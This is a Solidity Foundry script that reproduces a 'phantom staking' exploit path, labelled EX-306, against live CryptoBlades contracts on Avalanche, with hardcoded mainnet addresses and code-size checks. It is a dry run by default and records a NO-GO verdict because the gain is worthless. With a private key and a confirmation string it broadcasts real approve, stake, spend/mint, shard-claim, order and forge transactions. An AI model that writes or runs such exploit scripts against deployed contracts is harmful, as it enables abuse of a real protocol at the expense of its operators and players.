// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function addr(uint256 privateKey) external view returns (address);
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IStaking {
    function stake(uint256 amount) external;
    function paused() external view returns (bool);
    function failsafeModeActive() external view returns (bool);
    function minimumStakeAmount() external view returns (uint256);
    function minimumStakeTime() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

interface IGame {
    function generateWeaponSeedUsingStakedSkill(uint32 quantity, uint8 chosenElement, uint256 eventId) external;
    function mintWeapon() external;
}

interface ISWM {
    function eventCount() external view returns (uint256);
    function getEventInfo(uint256 eventId) external view returns (string memory, uint8, uint256, uint256, uint256);
    function getUserShardsRewards(address user) external view returns (uint256);
    function claimShardRewards(uint256 eventId, uint256 amount) external;
    function orderSpecialWeaponWithShards(uint256 eventId, uint256 orderOption) external;
    function forgeSpecialWeapon(uint256 eventId) external;
    function userOrderOptionForEvent(address user, uint256 eventId) external view returns (uint256);
    function userForgedAtEvent(address user, uint256 eventId) external view returns (bool);
}

/// @notice EX-306 CryptoBlades phantom staking — guarded reproduction/demo script (NO-GO).
/// Dry-run by default: preflight reads only, no transaction signed or sent.
/// Broadcast requires CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX306_NO_GO and PRIVATE_KEY in env.
/// No private key or RPC URL is embedded; keys are read from env only and never printed.
contract CryptoBladesPhantomDemo {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CONSOLE = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant SKILL = 0x483416eB3aFA601B9C6385f63CeC0C82B6aBf1fb;
    address constant GAME = 0x46419526a59ec1d73b72620ae16da091bE8486bd;
    address constant STAKING = 0xE8f14F0a5a5f059ae060664e0f165B7e5A52e4e5;
    address constant STAKING_IMPL = 0xd5Ec50b887F2d52Dc2fee54aaAFbD506378564Ff;
    address constant SWM = 0x7825D5dA2Ce0dcA8733e40685a01Bd2eD90FC800;
    address constant SWM_IMPL = 0x8c0199fa81e953494C25fFa857A23006Fd194684;
    address constant GAME_IMPL = 0x93Afe8562C1F796f6334F8D50BE0509Db46D6AC0;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 constant CONFIRM_HASH = keccak256("YES_I_UNDERSTAND_EX306_NO_GO");
    uint256 constant EVENT_ID = 10;
    uint256 constant DEFAULT_STAKE = 8497704519576622016; // 8.497704519576622016 SKILL

    function _log(string memory s) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function _logUint(string memory key, uint256 v) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,uint256)", key, v));
        ok;
    }

    function _logAddr(string memory key, address a) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,address)", key, a));
        ok;
    }

    function run() external {
        require(block.chainid == 43114, "ABORT: wrong chain id (want Avalanche C-Chain 43114)");
        require(STAKING.code.length == 2141, "ABORT: staking proxy code size changed");
        require(STAKING_IMPL.code.length == 13340, "ABORT: staking impl code size changed");
        require(SWM.code.length == 2141, "ABORT: SWM proxy code size changed");
        require(SWM_IMPL.code.length == 16676, "ABORT: SWM impl code size changed");
        require(GAME.code.length == 2141 && GAME_IMPL.code.length == 21345, "ABORT: game code size changed");
        require(vm.load(STAKING, IMPL_SLOT) == bytes32(uint256(uint160(STAKING_IMPL))), "ABORT: staking impl slot changed");
        require(vm.load(SWM, IMPL_SLOT) == bytes32(uint256(uint160(SWM_IMPL))), "ABORT: SWM impl slot changed");
        require(!IStaking(STAKING).paused(), "ABORT: staking paused");
        require(!IStaking(STAKING).failsafeModeActive(), "ABORT: failsafe active");
        require(IStaking(STAKING).minimumStakeAmount() == 1e15, "ABORT: min stake changed");
        require(IStaking(STAKING).minimumStakeTime() == 604800, "ABORT: min stake time changed");
        (string memory evName, uint8 elem, uint256 endTime, uint256 supply, uint256 ordered) =
            ISWM(SWM).getEventInfo(EVENT_ID);
        require(endTime > block.timestamp, "ABORT: event 10 inactive");
        require(supply == 0, "ABORT: event 10 supply no longer unlimited");
        _log(evName);
        _logUint("event_element", elem);
        _logUint("event_endTime", endTime);
        _logUint("event_orderedCount", ordered);
        _logUint("staking_min_stake_wei", IStaking(STAKING).minimumStakeAmount());
        _logUint("staking_min_stake_time", IStaking(STAKING).minimumStakeTime());

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        address sender = pk != 0 ? vm.addr(pk) : address(0xBEEF);
        _logAddr("operator", sender);
        _logUint("operator_skill_balance", IERC20(SKILL).balanceOf(sender));
        _logUint("operator_shards_rewards", ISWM(SWM).getUserShardsRewards(sender));

        if (!armed) {
            _log("DRY_RUN: preflight OK. VERDICT NO-GO (no weapon exit: 0 sales >2y, no bids).");
            _log("Setup cost ~$2.89; minted weapons realizable value $0; per-address event limit = 1.");
            _log("Set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX306_NO_GO and PRIVATE_KEY only to reproduce path.");
            return;
        }

        string memory action = vm.envOr("ACTION", string("stake"));
        uint256 stakeAmt = vm.envOr("STAKE_WEI", DEFAULT_STAKE);
        if (keccak256(bytes(action)) == keccak256(bytes("approve"))) {
            vm.startBroadcast(pk);
            IERC20(SKILL).approve(STAKING, type(uint256).max);
            vm.stopBroadcast();
            _log("BROADCASTED approve(STAKING, max) [NO-GO reproduction only]");
        } else if (keccak256(bytes(action)) == keccak256(bytes("stake"))) {
            require(stakeAmt >= IStaking(STAKING).minimumStakeAmount(), "ABORT: stake below min");
            require(IERC20(SKILL).balanceOf(sender) >= stakeAmt, "ABORT: insufficient SKILL");
            vm.startBroadcast(pk);
            IStaking(STAKING).stake(stakeAmt);
            vm.stopBroadcast();
            _logUint("staked_balance", IStaking(STAKING).balanceOf(sender));
            _logUint("shards_rewards_after_stake", ISWM(SWM).getUserShardsRewards(sender));
            _log("BROADCASTED stake [NO-GO reproduction only]");
        } else if (keccak256(bytes(action)) == keccak256(bytes("spend"))) {
            uint256 cycles = vm.envOr("CYCLES", uint256(4));
            require(cycles >= 1 && cycles <= 20, "ABORT: CYCLES 1..20");
            vm.startBroadcast(pk);
            for (uint256 i = 0; i < cycles; i++) {
                IGame(GAME).generateWeaponSeedUsingStakedSkill(10, 0, 0);
                IGame(GAME).mintWeapon();
            }
            vm.stopBroadcast();
            _logUint("residual_staked_balance", IStaking(STAKING).balanceOf(sender));
            _log("BROADCASTED spend cycles [NO-GO reproduction only]");
        } else if (keccak256(bytes(action)) == keccak256(bytes("claim"))) {
            require(ISWM(SWM).getUserShardsRewards(sender) >= 300 ether, "ABORT: not enough accrued shards");
            require(ISWM(SWM).userOrderOptionForEvent(sender, EVENT_ID) == 0, "ABORT: Limit 1 already used");
            vm.startBroadcast(pk);
            ISWM(SWM).claimShardRewards(EVENT_ID, 300);
            ISWM(SWM).orderSpecialWeaponWithShards(EVENT_ID, 3);
            vm.stopBroadcast();
            _log("BROADCASTED claimShardRewards + orderSpecialWeaponWithShards(event 10, option 3)");
        } else if (keccak256(bytes(action)) == keccak256(bytes("forge"))) {
            require(!ISWM(SWM).userForgedAtEvent(sender, EVENT_ID), "ABORT: already forged");
            vm.startBroadcast(pk);
            ISWM(SWM).forgeSpecialWeapon(EVENT_ID);
            vm.stopBroadcast();
            _logUint("forged_flag", ISWM(SWM).userForgedAtEvent(sender, EVENT_ID) ? 1 : 0);
            _log("BROADCASTED forgeSpecialWeapon(event 10) [NO-GO reproduction only]");
        } else {
            revert("unknown ACTION (approve|stake|spend|claim|forge)");
        }
    }
}
